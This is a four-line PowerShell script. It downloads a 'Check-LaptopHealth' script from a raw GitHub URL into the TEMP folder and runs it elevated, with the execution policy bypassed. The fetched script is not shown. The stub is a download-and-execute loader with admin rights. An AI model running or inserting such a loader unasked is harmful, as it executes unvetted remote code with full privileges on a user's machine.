#Requires -Version 5.1
$u="https://raw.githubusercontent.com/ceck95/test-window/main/Check-LaptopHealth.ps1"
$f="$env:TEMP\chk.ps1";irm $u -OutFile $f
Start-Process powershell -Verb RunAs -ArgumentList "-EP Bypass -NoExit -Command `"& '$f'`""
